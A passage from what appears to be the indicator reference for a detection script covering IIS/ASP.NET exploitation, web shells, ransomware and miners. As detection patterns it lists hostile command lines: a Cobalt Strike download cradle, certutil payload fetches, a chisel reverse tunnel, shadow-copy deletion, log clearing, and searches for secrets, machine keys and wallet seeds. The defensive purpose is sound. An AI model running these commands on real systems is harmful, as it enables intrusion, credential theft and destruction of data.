| `ant.aspx` in a web root (Medium: one vendor, a short name) | Reported AntSword-compatible web shell | AW |
| `C:\ProgramData\DeviceHealth_<10 hex>\` (`payload.dat`, `project.xml`, `task.xml`), `C:\ProgramData\DeviceHealth_marker_<10 hex>.txt` | Sorry ransomware work folder and status marker. The payload deletes them, but a failed step leaves them behind (High) | H, U42 |
| Scheduled task `\Microsoft\Windows\DeviceHealth\D<10 hex>` | Runs `MSBuild.exe` as SYSTEM once and is then deleted, so events 4698 and 106 may be the only trace (High) | H, U42 |
| `C:\Windows\Temp\nemesis_url-main_<PID>.txt` (H); `C:\Windows\SystemTemp\nemesis_url\main_<PID>.txt` (U42) | Staging record the loader writes in the IIS worker. The two vendors give different paths; the script checks both (High) | H, U42 |
| `C:\Windows\Temp\H_<6 hex>\` | Loader staging files (Medium: one vendor) | U42 |
| Files ending `.tmpac` | Temporary name of encrypted configuration files, next to `.tmpab` (`NEM-RANSOM-001`) | H, U42 |
| Mutex `Global\WinSingle`; qTox ID `7584478F2ACF7AA64AFFAA5A6D486B83706F1602B2C2617A60287B1FB12E9A284B369A2AD0F4` in the ransom note | Not checked: the script does not list mutexes, and the ID is only in the note | H, U42 |
| `lib_<random>.aspx` in the web root, `C:\Windows\TEMP\lib_<random>.b64` | Second web-shell method; the page loads an AES-encrypted .NET assembly (the page name is Medium) | FE |
| `svchost.exe_<n>.b64` (FE), `cve.exe_<n>.b64` and `GodPotato.exe_<n>.b64` (SY) in Temp | Payloads sent in Base64 chunks and joined by PowerShell | FE, SY |
| `default_<4 letters>.ashx` in a web root (`default_jsbg.ashx`, `default_ojps.ashx`) | Encrypted web shell (Medium: a name pattern from two single sightings) | FE, HL |
| Scheduled tasks `c2pytmp`, `c2sys` | c2py implant, deleted by the operator at the end (High) | SY |
| `pythonw.exe` in `C:\ProgramData\Microsoft\Windows\Caches\<32 hex>\`, started by `WmiPrvSE.exe` | c2py implant (Medium: the folder name is a pattern) | SY |
| `C:\Windows\Temp\b.ps1`, `C:\Users\Public\b.tmp`, `C:\Users\Public\b.ps1` | NemesIIS-VBS stager and its fallback | SY |
| `install_status.txt`, `remote_install.log` | Written by `i.ps1`; Symantec gives no folder, so they are not checked | SY |
| `C:\ProgramData\svcd\svcd.exe`, `C:\ProgramData\svcnet.exe` (a modified chisel) | Custom agent and tunnel (Medium: one vendor, plain names) | SR |
| Scheduled task `\Microsoft\Network\svcn` | Restarts the chisel client every 15 minutes (Medium: a plain name) | SR |
| IIS module `FmMod` | Malicious HttpModule (`NEM-IIS-001`, Medium) | SR |
| An extension other than `.aspx` mapped to ASP.NET pages in a `web.config` (a handler with `PageHandlerFactory`, or a `PageBuildProvider`); `.q7x` files in a web root | SOCRadar saw `.q7x` registered so that the shells did not end in `.aspx` (`NEM-IIS-001`, Medium) | SR |
| Generated VB source in `Temporary ASP.NET Files` with the repair statements renamed (`#If n=0`, `Sub P(__ctrl)`) and an RD Web Access carrier (`tsportalwebpart\Default.aspx`, `tsportalwebfeed\WebFeed.aspx`), or C# compiled with `CompileAssemblyFromSource`; event 4663 reads of any WinSxS `.aspx` by `w3wp.exe` | The Sorry ransomware loader and a SharePoint machine-key stealer (`NEM-CACHE-001`, `NEM-AUDIT-001`) | LV |
| `C:\ProgramData\windows-check-tools.exe`; Run value `GoogleUpdeter` | Go implant copy (Medium) and its start-up entry (High) | DD |
| Scheduled task `SysSh2`; services named `zc` and 14 or more digits | SYSTEM execution (High) and Impacket-style service execution (Medium) in a global campaign | SR |
| Scheduled tasks `MyTaska` (starts `C:\Windows\Temp\conhoz.exe` as SYSTEM every five minutes; on 28 devices), `WHDL_ps_wget` (WS), `WinSvcCacheUpdate` (ZS, starts `nm-dog.bat`), `IISCacheMaintenance` (WZ, puts the web shell back at start-up) | Persistence (Medium: one source each) | WS, ZS, WZ |
| An Edge update task (`MicrosoftEdgeUpdateTaskMachineCore` / `MachineUA`) that does not start `MicrosoftEdgeUpdate.exe` | Heuristic, no vendor signature: a task hiding behind the Edge updater's name (Medium) | - |
| `C:\ProgramData\wmca-<8 hex>` with `nm-dog.bat` | Restarts the miner (Medium: one source) | ZS |
| `C:\ProgramData\MinerMonitor\` | Folder of a miner-management agent installed in a December 10 wave (Medium: one source for the folder; DD names the same agent) | RQ |
| `CSFalconService.exe` in a Temp folder | Second stage that poses as CrowdStrike's sensor, whose real file is under Program Files (Medium: one source) | WZ |
| `C:\Windows\Temp\n<7-8 digits>.txt` | Command output (Medium: one source, a plain name) | ES |
| Scheduled task `UpdateIntegrity`; `datacheck.js`, `mcbuilder.exe` or `mrmcoreR.dll` in a Temp folder | Possible Pikabot (not confirmed): the task restarts the script at logon, and a copy of the real `mcbuilder.exe` loads the malicious DLL. Both Windows names also exist in System32, where they are normal (Medium: one source) | H |
| Scheduled tasks `WinDefUpd` (every 30 minutes) and `WinDefUpdBoot` (at logon), as SYSTEM | The Autohunt worm downloads its loader again (High). **Remove them before you clean up**: deleting only the files brings the worm back | MSB, BZ |
| Scheduled task `<name> HourlyUpdate <program>` (hourly, as SYSTEM) | The Autohunt loader's own task: downloads `dllhost.exe` and starts it (Medium: one source) | BZ |
| `sihosts.exe`, `iisadmin.exe.exe` as a running program or in a Temp folder | The Autohunt worm and its loader (High; the Windows file is `sihost.exe`) | MSB, BZ, ET |
| `iis.exe`, `iisadmin.exe`, `dll.exe` | Other names of the loader. `iis.exe` and `iisadmin.exe` in a Temp folder are High; `dll.exe` there, and any of the three as a running program, Medium: short names | MSB, BZ |
| `dllhost.exe` or `fontdrvhost.exe` outside the Windows system folders, in a service, scheduled task, Run value, running program or Temp folder | Names of real Windows files. The Autohunt loader uses the first, the iis2shell backdoor the second (High) | BZ, MSB, FG, DD |
| `C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe`, `C:\Users\Public\MicrosoftEdgeUpdate\dllhost.exe` | Where the Autohunt loader installs itself, with the file dates of real .NET files (Medium as a file alone: one source) | BZ |
| `fontdrvhost.exe` in `ProgramData\Microsoft\Windows` or `AppData\Roaming\Microsoft\Windows`; scheduled task `\Microsoft\Windows\fontdrvhost`; Run value `fontdrvhost` | iis2shell, a backdoor that reads its C2 from a contract on the Polygon blockchain (file and task name Medium: one source; High when a task or Run value starts the fake file) | FG |
| Scheduled tasks and Run values `WinUpdate` or `WinComponent` with four or five capitals and digits behind them (`WinUpdateZUJS3`, `WinComponentJVHZF`, `WinUpdateE7RH`) | Other FleetAgent V8 installations (Medium: Field Effect quotes other researchers) | FE |
| `MinimumStackCommitInBytes` of 64 MB or more, or a `Debugger` on a backup or sync program, under `Image File Execution Options` | Keeps that program from starting. Weaxor did this to Synology and cloud backup agents before it encrypted files (`NEM-RANSOM-004`, Medium). No vendor gives a limit; 64 MB is this project's, far above a real stack size | SO, FE |
| `i.bat` in `C:\Windows\Temp` | The saved `install-1.bat` (Medium: one source, a plain name) | GZ |
| `biont_status.log`, `hwa_status.log` in `C:\Windows\Temp` | Status logs of a tool that loads vulnerable drivers to switch protection off (Medium: one source) | A |
| `C:\Windows\Temp\nm\` | Staging folder made through the web server (Medium: one source) | FC |
| Defender exclusions for `iis.exe`, `iisadmin.exe`, `sihosts.exe` or `v3.5\dllhost.exe` | The Autohunt loader excludes its own files. An exclusion for `dllhost.exe` in System32 is not reported: some products ask for it | MSB |
| `conhoz.exe`, `upsupx3.exe`, `cap.run-<hex>.ps1` in `C:\Windows\Temp` | Started by the `MyTaska` task, creates that task, and the first stage of a privilege escalation framework (Medium: one source) | WS |
| `C:\Windows\Temp\cs_sync.exe` (chisel), `zcs.exe`, `recon2.bat`, `deliver.out`, `srv.bin`, `zcj_sam.hiv`, `zcj_sys.hiv`; `cache_y3rso1.aspx` in a web root | Staging files, hive copies and a loader route (Medium: one vendor, plain names) | SR |
| Scheduled tasks `ScanNet`, `CredHunt`, `UL2`, `POST2`, `CRED3` to `CRED6`, `W1`, `WPUT`, `FIX1`, `SCAN1`, `UPLOAD1` (as SYSTEM) | The pentest crew's tasks (Medium: plain names) | LV |
| `C:\Windows\TEMP\ps64.exe` (PrintSpoofer), `up2.ps1`, `cred1.ps1` to `cred6.ps1`, `collect2.ps1`; `z1.aspx` to `z9.aspx` and `payload.aspx` in web roots | The pentest crew's files (Medium) | LV, SR |
| `nx.aspx`, `nx.php`, `Nxploited.aspx`, `Nxploited.php` in a web root | Shells of the Nxploited tool (Medium) | LV |
| `nms<hex>.txt` in the web root or in Temp | Command output written where it can be downloaded (High) | HF, HL |
| Files ending `.nmss`; scheduled task `XMRIGM` (every two minutes) | NMS1 ransomware (`NEM-RANSOM-001`; Divert says its recovered keys can restore files of this build) and the same operator's miner (High). The ransom note `README_RESTORE.txt` is not checked: the name is generic | DV |
| `Chrome-<n>.exe` in Temp (`Chrome-1.exe`, `Chrome-2.exe`, `Chrome-111.exe`) | Miner loader (High) | BD, HL, RD |
| `recon.ps1`, `recon.ps1.b64`, `l4.status`, `l4.lock`, `miner.version`, `miner.log` in `C:\Windows\Temp` | A recon script rebuilt from Base64, and files left by the `l4.ps1` miner loader (Medium: one source, plain names) | RD |
| `defauIt.aspx` (a capital I in place of the l) in a web root | Web shell named to pass for `default.aspx`; reported whatever its age (Medium: one source) | RD |
| `defauIt.aspx` in a WinSxS `aspnet_webadmin` folder | A crew took ownership of the carrier folders and renamed `default.aspx`, so that other attackers' requests fail (Medium: one source) | U42 |
| `iisexpress_worker.exe`, run from an `ASPNET_Cache` folder | XMRig 6.27.0 under a new name; IIS Express has no program of that name (High in a command line or running process) | U42 |
| `preStartInitList.web` in `Temporary ASP.NET Files`, changed in the window | Unit 42 saw an attacker DLL in that cache listed there, so that it loads at every app pool start and answers exploit requests without the operator's header with an empty 200. ASP.NET also writes the file for ordinary sites: Info, a pointer to check the assemblies it names | U42 |
| `App_Web_*.dll` in `Temporary ASP.NET Files` whose class name holds VB code (`end_sub_shared_sub_new_`) before the WinSxS page path (`windows_winsxs_`), or whose stored page path breaks out after a quote, a comma and a line separator | A page ASP.NET compiled from an exploit request (`NEM-CACHE-001`). ReversingLabs found this in 24,657 DLLs, more than 99% of them exploitation; SentinelOne describes the same class name. The finding names the kind of code: Sorry ransomware delivery, command execution, output read-back, secret theft, or a probe. High when written while the server ran the unpatched code, otherwise Medium | RL, S1 |
| An assembly named `NemMod` (found as `ns2.dll`), new in a web root, or in `Temporary ASP.NET Files` | NemMod, an ASP.NET backdoor that hooks the IIS request pipeline to run commands through existing pages (`NEM-IIS-001`, Medium: one source). Its hash is listed above | AW |
| A copy of a registry hive (8 KB or more, starting with `regf`), new in a web root, such as `s_sam.txt`, `s_sec.txt`, `s_sys.txt` | The SAM, SECURITY and SYSTEM hives saved where the web server hands them out, to take password hashes (High) | LV, S1 |
| The same, created in the window in a Temp folder, `C:\ProgramData` or `C:\Users\Public` | Hives saved to read password hashes offline (Medium, Low confidence: backup and imaging tools also save hives) | S1, LV |
| New `iisstart.aspx`, `cache.aspx`, `<name>.bak-nm` or `NMSPLANT<random>.txt` in a web root | A web shell dropped as `iisstart.aspx` to blend in with the default page, `cache.aspx` replaced after a backup to `.bak-nm`, and the proof file of the Japan operator (Medium: real sites can have the first two names, so only new files count) | S1, LV |
| `Core_v<digits>.aspx`, `fm_<hex>.aspx`, `sso-status.aspx` in a web root | Reported web shells (Medium: one source) | S1 |
| `C:\Windows\Temp\nem-rat-staging-<32 hex>\` (`hpdiags.exe`, `libxml2.dll`, `msvcp110.dll`, `msvcr110.dll`), `nem-rat-bundle-<32 hex>.enc` (starts with `NEMB1`) | A RAT side-loaded by an HP diagnostics program (Medium: one source) | S1 |
| `C:\Users\Public\Music\AppVShNotify.exe` and `sspicli.dll`, `C:\Users\Public\Downloads\JRService.exe` and `JRTools.dll`, `C:\Users\Public\Libraries\runtime.dll`, `C:\ProgramData\psl.exe` and `libpsl-5.dll` | DLL side-loading drops (Medium: one source) | S1 |
| `C:\ProgramData\ag834_chisel.exe`, `C:\ProgramData\clever.exe`, `C:\ProgramData\w\wl.exe` and `pc_stage.log`, `C:\ProgramData\Microsoft\Windows\Caches\WUHealth\layera.ps1` | Tunnel, payload and staging files (Medium: one source) | S1 |
| In a Temp folder: `machinekey-<name>.ps1` / `.bin`, `machinekeys.json`, `get-machinekey.exe`, `york-potato.bin`, `SigmaPotato.bin`, `deadpotato.bin`, `GoEfsPotato-admin.exe`, `PrintNotifyCustom.cs`, `<name>-stage.ok` / `.err`, `rdweb-clean-observe-<12 hex>-<n>.txt`, `mshlpda32.dll`, `MicrosoftUpdateDaemon.exe`, `sv<4 hex>.exe`, `nms<6 chars>.txt`, `o<8 hex>` / `o<8 hex>e` | Machine-key theft, privilege escalation, staging and command output (Medium: one source; short names only in a Temp folder) | S1 |
| In a Temp folder: `mk.exe`, `mk.bat`, `mimikatz.exe.b64`, `ch.exe`, `ar.ps1`; `C:\ProgramData\mk.stdout`, `a.bat`, `a.b64` | Credential theft and tunnel files of IIS2Bleed operator A (Medium: one source) | LV |
| `SvcTelemetry.exe`, `SvcTelemetry.dll` in a Temp folder; an `AppInit_DLLs` entry | The Japan operator's beacon, listed in `AppInit_DLLs`: Windows loads those DLLs into programs that load `user32.dll` when `LoadAppInit_DLLs` is 1 and Secure Boot is off. An entry that loads a DLL from a Temp folder, `C:\ProgramData` or `C:\Users\Public` is Medium, any other entry Info; the DLL's hash is checked | LV |
| `Software\Microsoft\Windows\CurrentVersion\AppID\Config` under HKLM or a user's hive; screen saver `PhotoFrame.scr`; logon script `wscript-host.cmd` (`UserInitMprLogonScript`) | DSHBackdoor's settings, and how it starts again (Medium). Windows does not create that key | TR |
| Scheduled tasks `chp` (keeps a chisel tunnel to port 443 alive) and `upjob` | Medium: one source each | LV, S1 |
| `win.exe` directly in `C:\Windows\Temp`, `C:\Windows\SystemTemp` or a user's or app pool's `AppData\Local\Temp` | The payload that exploit commands download from 160.119.71[.]127 and start; neither vendor saw it run on a server. Medium: a plain name, so check its hash and when it was written. Not in subfolders, and no other name | FE, HL |
| `nemes_ews`, `svchost2.exe`, `ncl.b64`, `poc_nemesiis_rce.txt` in a Temp folder | Exploit check output, a payload copy and a Base64 chunk file (Medium: one source each) | GZ, CY, WT |
| `GetMachineKey.aspx`, `aspnet_owa_auth.aspx` in a web root (such as Exchange's `FrontEnd\HttpProxy`) | Pages that read Exchange's machine keys (Medium; High when the file holds key-reading code such as `MachineKeySection`, as other shell code) | GZ |
| `w.tmp` in a web root | Left by a write test (`echo f2i>"C:\inetpub\wwwroot\w.tmp" && if exist ... echo WRITE_OK`) (Medium) | HL |
| Service `MyDaemon`; a scheduled task described as `Background agent.` that runs `watchdog.cmd`; a Run value that starts `watchdog.cmd`; `MyDaemon-Agent.lnk` in a Startup folder | Persistence of the XMRig miner `daemon.exe` in the Millenium RAT chain (`NEM-PERSIST-002`, Medium / Moderate) | TL, OS |
| Auto-generated machine keys under `AutoGenKeys` of 4.0.30319.0 and 2.0.50727.0 (also under `WOW6432Node`), and `AutoGenKey*` values in a loaded profile's `HKU\<SID>\Software\Microsoft\ASP.NET\<version>` | Keys to rotate after a High finding: an app pool keeps its key in its own profile when it loads one. A pool recreated with the same name gets the same SID and keeps its old key. Info, a list; key values are never read | DA |

## Command lines (children of w3wp.exe)

| Pattern | Context | Source |
|---|---|---|
| `vssadmin delete shadows`, `wmic shadowcopy delete`, `wbadmin delete catalog`, `bcdedit ... recoveryenabled no`, `cipher /w:`, `Disable-ComputerRestore` | Weaxor deletes shadow copies and restore points and wipes free space (`NEM-RANSOM-002`, High from any parent). 360 describes the behaviour; these are the usual Windows commands for it, not quoted from 360 | 360 |
| `net stop` / `sc stop` / `taskkill` of SQL Server and other databases, `wevtutil cl`, `Clear-EventLog`, `Set-MpPreference -Disable...`, `powercfg /setactive` High performance | Weaxor stops database services, clears logs (360: through the event-log API, so `NEM-RANSOM-003` also reads the cleared-log events), switches protection off and sets the High performance power plan (`NEM-RANSOM-002`: High from `w3wp.exe`, Medium otherwise) | 360 |
| `sqlservr.exe` starting `cmd.exe`, PowerShell or another script host | `xp_cmdshell` or an OLE / CLR procedure used by the SQL trojan (`NEM-SQL-001`) | 360 |
| `cmd /c echo NMS-<12 hex>,%COMPUTERNAME%,%USERNAME%,%PROCESSOR_ARCHITECTURE%` | Recon marker with a new ID per request | HL |
| `echo RCEM:[%COMPUTERNAME%] & ver`, output closed with `NEMESIIS-END` | Recon, read back later | HL |
| `whoami > %TEMP%\nms<digits>.txt 2>&1` | Command output kept for read-back | HL |
| `c"e""r""t""u""t""i""l" -"u""r""l""c""a""c""h""e" -split -f ...` | certutil with quotes between the letters, which `cmd.exe` drops. The script removes quotes and carets before it matches a command line | HL |
| `certutil ... WebGrease.Ext.dll` (port 8099 on the sender), `Invoke-WebRequest .../client_console.exe` | Payload downloads | HL |
| Monero wallet `88Qy822SRP82GzmPnGFga8D3sCKm4JkZnFAst46UEeaDaWDhdxQA8mp3G2Z3J2AU5yZmuPR6o4reBDDc2XghR6SASRve2s9` | Wallet of the dropped XMRig. Its config is built in, so the wallet only shows if a miner is started with it on the command line | HL |
| `cmd /c whoami&echo RCE:&set /a <8 digits>-1` | Variant A test | FE, R7 |
| `cmd.exe /c echo HG<8 hex> && whoami` | Variant B test | FE |
| `powershell -NoP -NonI -Exec Bypass -EncodedCommand` | Variant C probe | FE |
| `powershell.exe iex(irm('http:{0}{0}…'-f[char]47))` | Variant D | FE |
| `echo NEMESIIS-RCE:<id>-<host>$&whoami`, `echo NMT…`, `ENDNMSS`, `NEMESIIS-END`, `@@<10 hex>:<n>:B@@` | Tool markers | FE, R7 |
| `echo KH-END` appended to `%TEMP%\kh_of<id>`, errors to `%TEMP%\kh_ef<id>` | A later variant (2026-12-14) that no longer writes `NEMESIIS-END`; a search for that marker alone misses it | FE |
| `NEMESIIS-CMD-BEGIN-<8 hex>` / `NEMESIIS-CMD-END-<8 hex>-<exit code>`, `__NEMESIIS_DONE__` with `nmx_<8 hex>.txt`, `NEMESIISEND9F3A` with `nem_<8 hex>.txt` | Markers around and after command output; matched through the word `NEMESIIS` | SO |
| Mutex `NEMGUARD-<12 hex>` (and `-PREFLIGHT`), `NEMGUARD-HEARTBEAT`, `NEMGUARD-SYNTAX-OK`, `NEMESIIS-EXEC:<8 hex>`, `NEMESIIS-RUN:<8 hex>` in a hidden PowerShell | A guard a crew leaves after a break-in: it closes the hole in memory and tests it again, so outside scans call the server safe until it restarts. Its requests come from the server itself, with the User-Agent `nemesiis-local-guard` | HL, LV |
| `w3wp.exe` of the Exchange Web Services app pool starting `vbc.exe` | Attempts to steal the machine keys of Exchange servers; Huntress: the compiler alone does not prove that a key was taken. Medium, as `vbc.exe` is for every app pool | H |
| `w3wp.exe` starting `notepad.exe` | Sophos found a stager injected into such a `notepad.exe`; ThreatDown saw one start the Weaxor encryptor. High as a process event and as a running child of `w3wp.exe` | SO, TD |
| `findstr /s /i /c:machineKey …\Config\*.config` + `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s` | Machine key theft | FE, R7 |
| `appcmd.exe list config /section:system.web/machineKey`, `aspnet_regiis.exe -pd` / `-pdf system.web/machineKey`, `[MachineKeySection]::GetApplicationConfig()`, `AutoGenKeyV4` | Machine key discovery | H |
| `w3wp.exe` starting `vbc.exe` twice per request (and `vbc.exe` / `csc.exe` starting a shell) | Exploit compiles the injected code; normal apps also compile, so this is a lead only. The script reports `w3wp.exe` starting `vbc.exe` as Medium and `csc.exe` as Info (every C# site compiles pages, for example right after patching) | H, FE, SRA |
| `findstr /i "physicalPath" …\applicationHost.config` | Web root lookup | FE |
| `certutil -decode` / `certutil -urlcache -split -f` | Payload / web shell drop | FE |
| `(echo\|set /p=<base64>)` repeated | Chunked file upload | FE |
| `findstr /si /i /m "password … AWS_ACCESS_KEY_ID … DATABASE_URL"` | Secret harvesting | FE |
| `set \| findstr /i "AWS_ …"` | The environment printed and filtered for cloud and AI provider keys (with `AWS_`, `AZURE_`, `API_KEY`, `ACCESS_KEY`, `SECRET` or `TOKEN` in the `findstr` part) | RQ |
| `findstr` or `Select-String` with `metamask`, `mnemonic` or `seed phrase` | Search of the web root and user profiles for wallet secrets (`bitcoin` or `wallet` alone is not matched) | RQ |
| `curl.exe` to `169.254.169.254` / `metadata.google.internal` | Cloud credential theft | FE |
| `netsh wlan show profiles` | Wi-Fi credential discovery | FE |
| `IEX ((new-object net.webclient).downloadstring('hxxp://38.33.137[.]165:30858/Wmdrb'))` | Cobalt Strike | R7 |
| One `cmd.exe` line from `w3wp.exe`: `hostname`, `%USERDOMAIN%` / `%USERDNSDOMAIN%`, `whoami`, `whoami /groups` filtered for `Domain Admins`, `net user /domain`, `net group "Domain Computers" /domain`, output sections labelled `~~D~~`, `~~DNS~~`, `~~W~~`, `~~DA~~`, `~~U~~`, `~~C~~`, `~~END~~`, output to `%TEMP%\o`, errors to `%TEMP%\e`, ending with `NEMESIIS-END` | AD discovery variant (update 9, 2026-12-11 23:20 UTC). Field Effect describes the parts; it does not print one literal command | FE |
| `cmd /c echo artex-7421` (framework name plus an intent number) | ARTEX execution marker | MSB |
| `ARTEX-P5-` status strings | May come from ARTEX or imitate it (FE); not attribution | FE |
| RAT owner GUID `63ea7e71-dffd-4f44-9e4f-198188f7e4ff`, header `X-Bot-Secret` | RAT command and control | NA |
| `nemesis_part_`, `NEM_C2`, `nms-6f2a91c4`, `nemesis_collect`, `ps_7194d050` (run with `PsRun`) | Strings of the `nms` / `nc.ps1` cloud-credential stealer | A, K |
| `NMSXMARK` (K), `__NEM_` (H), `__NO_WEBCONFIG__` (EL) | Tool markers | K, H, EL |
| `ARTEX-FLEET-REUSE`, `-DL`, `-DLERR`, `-PROC`, `-NET`, `-ERR` | ARTEX-style status lines (`NEM-ARTEX-001`); Cynet calls the ARTEX link suspected | CY |
| `WebConfigurationManager.GetSection("system.web/machineKey")` | Machine key read in PowerShell | H |
| `set /a <4 digits>+<4 digits>` | Execution check. Info unless `w3wp.exe` started it: any batch file can add numbers | H |
| `wmic process call create`, `([wmiclass]'Win32_Process').Create(`, `netsh winhttp show proxy`, `robocopy <share> NULL /L ... /BYTES`, `fsutil file createnew <file> 41943040` | Payload started through WMI (parent `WmiPrvSE.exe`, not `w3wp.exe`), proxy check, share sizing, a test file to time uploads. Medium, High from `w3wp.exe` | LV, EL |
| `nw2.exe`, `nwt.exe`, `7d7f94ffc8.ps1` | TdAgent loader download and the second-wave ransomware script | AW |
| `"...\MSBuild.exe" /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_<10 hex>\project.xml"`; `schtasks /Create /XML ...\DeviceHealth_<10 hex>\task.xml`; `FileEncryptor20`; `nemesis_url` | Sorry ransomware launch. `w3wp.exe` starting `MSBuild.exe` is High on its own (U42) | H, U42 |
| `powershell -NoProfile -WindowStyle Hidden -File C:\Windows\Temp\b.ps1 -Detachneng` | NemesIIS-VBS stager | SY |
| `c2py_install\phantom.ps1` running `install_en.ps1 -SkipDownload -SevenZip 7z.exe` | c2py implant install | SY |
| `echo NEMESIS_OK` | Execution check, sent nine times in four seconds | HL |
| Searches for HashiCorp Vault references and connection strings; access to `IPC`, `NETLOGON`, `SYSVOL` shares; local Azure Arc identity endpoint; PrintSpoofer, GodPotato | ARTEX post-exploitation (Microsoft gives no port or path for the Arc endpoint: the script matches the documented local endpoint `localhost:40342` and `IDENTITY_ENDPOINT`) | MSB |
| `appcmd set config /section:httpLogging /dontLog:True`, `Set-WebConfigurationProperty ... httpLogging ... dontLog ... $true` | HTTP logging switched off (`NEM-IIS-003`, always High) | SG, EL |
| `appcmd add module` / `install module`, `New-WebGlobalModule`, `New-WebManagedModule`, `gacutil /i`, `System.EnterpriseServices.Internal.Publish` | IIS module or GAC install, a known way to plant an IIS backdoor (`NEM-IIS-003`) | MS22 |
| `appcmd list apppool /text:*`, `/text:` with `password`, `processModel` or `userName`, `/config`, `connectionstring`; `aspnet_regiis -pdf connectionStrings` | App pool passwords or connection strings read out (`NEM-IIS-003`) | EL |
| `del`, `erase`, `rmdir`, `Remove-Item` and similar on `\inetpub\logs\`, `\LogFiles\W3SVC*\` or `\LogFiles\HTTPERR\` | IIS or HTTPERR logs deleted (`NEM-IIS-003`). Retention scripts do this too | SG |
| `/Swagger/<word>/ver2/` (`DoFor`, `Recite` as well as `Display`, `Define`) | Reverse-HTTP stager paths in command text | R7, HL |
| `svchost.exe --supervise` | Watchdog mode of the EtherHiding implant | DD |
| `chisel.exe client <host>:8443 R:socks` | Reverse SOCKS proxy from the web server | LV, SR |
| `X-Nemesis-Token` | Header the `nc.ps1` stealer sends to its relay (script text; it is outbound, so it is not in IIS logs) | LV, HF |
| `==SITES==`, `##SYSINFO##`, `credscan<n>.ps1`, `dllhostx.exe` | Output delimiters, a credential stealer run in memory and another name of the `cve.exe` implant | HF |
| `svcst2.exe`, `lsass3.exe`, `winlg5.exe` | Miner copies started by the `XMRIGM` task | DV |
| `Select-String -Path $env:APP_POOL_CONFIG -Pattern 'physicalPath=...'`, then a writable folder up to four levels deep | Web shell dropper looking for the web root; the PowerShell form of the `findstr /i physicalPath` search | RD |
| `WinDefUpd`, `WinDefUpdBoot`, `sihosts.exe`, `/sys/iis.exe`, `iispost.php` | The Autohunt worm: its tasks, its program, the loader download and the page that infections report to | MSB, BZ, ET |
| `ARTEX-AVK-` | Verification markers in a PowerShell script (`NEM-CMD-001`, Medium; the other ARTEX markers stay High) | FE (Blackpoint Cyber) |
| `NEMB1`, `MASSDEPLOY2`, `c2.ashx?op=getbuild`, `Temporary_Listen_Addresses` | The magic of an encrypted RAT bundle, a shell deploy script, a web shell C2, and an HttpListener on port 80 that needs no administrator URL reservation (`NEM-CMD-001`, Medium) | S1 |
| `NMSRV12` | The first line the Japan operator's beacon sends (`NEM-CMD-001`, Medium) | LV |
| `[System.Web.Configuration.MachineKeySection]` with reflection (`GetMethod`, `GetField`) | Exchange machine-key theft through a page or PowerShell (machine-key command, always High; also a key-reading web file) | GZ |
| `reg query` of `...\Microsoft\ASP.NET` without `AutoGenKey` | Machine-key discovery (`NEM-CMD-001`, Medium; Moderate confidence under `w3wp.exe`, Low otherwise: administrators run it too) | H (SigmaHQ PR #6750) |
| `daemon.exe --config config.json` | The miner of the Millenium RAT chain (`NEM-CMD-001`, Medium) | TL |
| `WRITE_OK`, `nemes_ews`, `ZCANARY`, `dnslog.cn` in a command that `w3wp.exe` started; `HELLO_`, `MARKER_` or `echo "===` there together with a URL | Exploit check markers and a web root write test (`NEM-CMD-002`, Medium / Moderate). Not matched in commands of other programs; Microsoft's three recon markers only with a URL, as in its hunting query | HL, GZ, CY, MSB |

Harvest-type commands (config reads, secret searches, archiving, uploads, domain discovery, cloud metadata) are
matched on every command on the host, so routine admin, backup and monitoring commands match them too. The script
rates them High when `w3wp.exe` started the command and Medium otherwise. Machine-key, credential-dumping and
potato privilege-escalation commands are always High, and so is switching IIS HTTP logging off. Domain discovery, domain share access, Vault searches and the
Azure Arc endpoint are everyday administration when a person runs them: Info unless `w3wp.exe` started them; so is
the `set /a` execution check.
Running `whoami` or `net user` is never on its own a sign of compromise.

## IIS logs

A request is what a client sent, so every pattern here is **Medium** (`ExploitationAttempt`): it shows an attempt, not
that code ran, whatever the status code. The patterns are matched on the URL; the address pattern on the client, proxy
and `X-Forwarded-For` addresses, and `NemesIIS` on the User-Agent. The Referer and other headers are never read for
them. One Medium row per pattern gives the count; the first lines follow as Info rows. A file from the web root served
to a client is Medium, and High only for an archive or dump (`.zip`, `.7z`, `.rar`, `.gz`, `.cab`, `.bak`, `.sql`,
`.dmp`) served to an address that also sent exploit requests. When the fix was installed and the server restarted before
the first attempt (and no finding says the fix may be off), the attempt rows are Info: the attempts met patched code.

| Pattern | Context | Source |
|---|---|---|
| Unicode quotes and line separators in any form: decoded, `%e2%80%9c` / `%e2%80%9d` / `%ef%bc%82` / `%e2%80%a8` / `%e2%80%a9`, `%u201c`, or replaced by `?` | Exploit requests (IIS may log the decoded or substituted form). The script matches them in the URL path, where the exploit puts them; the same characters in a query string alone are ordinary traffic (a search for text pasted from a word processor) and are only one input to `NEM-HTTP-001` | FE, AW |
| Path starting `/:”,1)` (U+201D), or `/:?,1)` after substitution; also with a VB type suffix such as `,1S)` | Exploit requests | FE, H (suffix: a community log query) |
| Requests for an `.aspx`, `.ashx` or `.asmx` page under `WinSxS`, or any path with `aspnet_webadmin` | Public PoC | FE, AW |
| User-Agent `nemesiis-exec` | Exploit tool in the 360 cases (`NEM-HTTP-007`, Info / Low) | 360 |
| Headers `X-P` (a Base64 .NET assembly loaded with `Reflection.Assembly.Load`; about 50 requests over 35 WinSxS paths), `X-Cmd` (`CreateObject("WScript.Shell").Exec` of the header value), `X-Marker`, `X-NT` | Only visible as custom log fields: sent by a client `NEM-HTTP-011`, `X-Marker` or `X-NT` in the reply `NEM-HTTP-008` | 360 |
| Mostly HTTP 500 responses | 360 saw mostly 500 responses on a host that was compromised: a 500 does not mean the attempt failed. The script never lowers a finding because of the status | 360 |
| User-Agents `nemesiis-go`, `nemesiis-go/1.0`, `nemesiis-cve-2026-142748-poc`, `nemesiis-9619`, `Sploitus.agency/1.0` | Exploit tools (`NEM-HTTP-007`; any `nemesis-` or `nemesiis-` name matches) | HL |
| Headers `X-C` (command; Lupovis saw it too), `X-F` (file to read back), `X-S: k7d2x` (module trigger), `X-Implant-Token`, reply header `X-NemesIIS` | Only visible as custom log fields (`NEM-HTTP-011`; `X-NemesIIS` in the reply `NEM-HTTP-008`). `X-Token` (a public exploit) is not matched: applications use that name for their own tokens | HL, LV |
| User-Agent `iis-scan/1.0` | Scanner of the WinHost crew (`NEM-HTTP-007`, Info / Low) | LV |
